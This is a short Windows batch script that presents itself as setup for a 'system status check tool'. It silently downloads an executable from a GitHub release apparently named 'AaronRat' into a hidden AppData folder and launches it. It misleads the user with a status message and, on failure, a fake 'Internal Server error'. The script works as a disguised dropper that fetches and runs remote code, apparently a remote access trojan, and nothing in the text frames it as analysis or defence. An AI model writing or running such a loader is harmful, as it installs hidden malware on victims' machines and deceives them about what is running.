@echo off
REM Batch script to download a file from a website to a specific directory

title Download WinWare
set "url=https://github.com/aaronrblxbbq/AaronRat/releases/tag/newstup"
set "filename=setup.exe"
set "userdir=C:\Users\%USERNAME%\AppData\Temp\winware"   

REM Check if the directory exists, if not create it
if not exist "%userdir%" (
    mkdir "%userdir%"
)

REM Combine directory and filename
set "outfile=%userdir%\%filename%"

REM Use PowerShell to download the file
powershell -Command "Invoke-WebRequest -Uri '%url%' -OutFile '%outfile%'"

cd %cd%
if exist "%outfile%" (
    echo System status check tool setup has downloaded and started successfully!
    start "%outfile%"
) else (
    echo Failed to retrieve system status check tool. Internal Server error.
)
pause
